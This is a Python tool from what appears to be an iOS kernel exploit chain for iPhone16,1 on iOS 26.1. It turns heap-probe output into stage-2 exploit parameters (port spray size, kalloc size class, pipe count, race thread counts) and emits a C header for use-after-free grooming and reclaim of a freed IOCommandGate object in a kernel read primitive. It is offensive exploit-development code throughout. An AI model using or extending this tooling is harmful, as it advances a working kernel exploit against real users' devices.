#!/usr/bin/env python3
"""读 zone_probe 的 JSONL，算 stage2 的初始参数。

输入：./jb26probe 的输出（一行一个 JSON）
输出：out/stage2_params.json + 一段人话结论

参数怎么来的（不是玄学）：
  · port 每连接占用 → 决定占位喷射要和连接数配几倍
  · 能打满的 pipe size → 决定用哪个 kalloc size class 做占位
  · 每轮耗时 → 估算"打中窗口"需要多少轮、会不会把设备拖死
"""

from __future__ import annotations

import argparse
import json
import sys
from pathlib import Path
from typing import Dict, List

if hasattr(sys.stdout, "reconfigure"):
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

HERE = Path(__file__).resolve().parent
DEFAULT_OUT = HERE.parent / "out" / "stage2_params.json"


def load(path: Path) -> List[dict]:
    rows = []
    for line in path.read_text(encoding="utf-8", errors="replace").splitlines():
        line = line.strip()
        if not line.startswith("{"):
            continue
        try:
            rows.append(json.loads(line))
        except json.JSONDecodeError:
            continue
    return rows


def analyze(rows: List[dict]) -> Dict[str, object]:
    ports_per_conn = 0.0
    classes: List[dict] = []
    windows: List[dict] = []

    for r in rows:
        p = r.get("probe")
        if p == "port_footprint":
            for item in r.get("open_types", []):
                ports_per_conn = max(ports_per_conn, float(item.get("per_conn") or 0))
        elif p == "pipe_spray":
            classes = r.get("classes", [])
        elif p == "window":
            windows.append(r)

    # 能打满（pipes == 512）且每页开销最大的那几个 size 才是候选
    saturated = [c for c in classes if c.get("pipes", 0) >= 512]
    pool = saturated or classes
    pool = sorted(pool, key=lambda c: -(c.get("wired_pages_delta", 0) / max(c.get("size", 1), 1)))
    best = pool[0] if pool else None

    fastest = min(windows, key=lambda w: w.get("us_per_iter", 1e9)) if windows else None

    # 喷射数量：让"占位对象数 ≈ 连接对象数 × 4"，覆盖释放后的空洞
    per_conn = ports_per_conn or 2.0
    spray = int(max(256, min(4096, round(per_conn * 4 * 128))))

    return {
        "target": {"device": "iPhone16,1", "ios": "26.1"},
        "ports_per_connection": round(ports_per_conn, 2),
        "spray_ports": spray,
        "candidate_size_class": best.get("size") if best else None,
        "candidate_pipe_count": min(512, spray // max(1, int(per_conn) or 1)) if best else None,
        "race": {
            "us_per_iter": fastest.get("us_per_iter") if fastest else None,
            "callers": fastest.get("callers") if fastest else None,
            "closers": fastest.get("closers") if fastest else None,
            "iters_per_second": round(1e6 / fastest["us_per_iter"], 1) if fastest and fastest.get("us_per_iter") else None,
        },
        "notes": [
            "candidate_size_class 是「能打满」的 class；stage2 占位对象必须和 IOCommandGate 同 class，",
            "所以下一步是用这一档做 A/B：占位后触发，看 panic 的 off:72 是否变化。",
            "spray_ports 是起点值，不是结论；实测按 2 倍步进加压。",
        ],
    }


def emit_header(res: Dict[str, object], path: Path) -> Path:
    """给 C 侧直接 include 的头文件，省得手抄参数。"""
    race = res.get("race") or {}
    lines = [
        "// 由 tools/analyze_probe.py 生成，别手改",
        "#ifndef JB26_STAGE2_PARAMS_H",
        "#define JB26_STAGE2_PARAMS_H",
        "",
        "#define JB26_PORTS_PER_CONN  %.2ff" % (float(res.get("ports_per_connection") or 0),),
        "#define JB26_SPRAY_PORTS     %d" % int(res.get("spray_ports") or 0),
        "#define JB26_SIZE_CLASS      %d" % int(res.get("candidate_size_class") or 0),
        "#define JB26_PIPE_COUNT      %d" % int(res.get("candidate_pipe_count") or 0),
        "#define JB26_RACE_CALLERS    %d" % int(race.get("callers") or 0),
        "#define JB26_RACE_CLOSERS    %d" % int(race.get("closers") or 0),
        "#define JB26_US_PER_ITER     %.2ff" % (float(race.get("us_per_iter") or 0),),
        "",
        "#endif",
        "",
    ]
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("\n".join(lines), encoding="utf-8")
    return path


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description="zone_probe JSONL → stage2 参数")
    ap.add_argument("path", help="probe 输出文件")
    ap.add_argument("-o", "--out", default=str(DEFAULT_OUT))
    ap.add_argument("--emit-header", action="store_true",
                    help="同时生成 chain/stage2_params.h 给 C 侧 include")
    args = ap.parse_args(argv)

    rows = load(Path(args.path))
    if not rows:
        print("没读到 JSON 行；确认 probe 输出被重定向到文件了")
        return 1

    res = analyze(rows)
    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(json.dumps(res, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    print("读入 %d 行探针数据" % len(rows))
    print("  port/连接        : %s" % res["ports_per_connection"])
    print("  建议喷射         : %d 个 port" % res["spray_ports"])
    print("  候选 size class  : %s" % res["candidate_size_class"])
    print("  竞态最快配置     : callers=%s closers=%s, %.2f 轮/秒"
          % (res["race"]["callers"], res["race"]["closers"], res["race"]["iters_per_second"] or 0))
    print()
    print("→ %s" % out)
    if args.emit_header:
        hdr = emit_header(res, HERE.parent / "chain" / "stage2_params.h")
        print("→ %s" % hdr)
    print()
    print("下一步：把这些值填进 chain/kread.c 的 uaf_groom()/uaf_reclaim()，")
    print("按 A/B 法确认 size class：占位前 panic 的 off 与占位后是否不同。")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
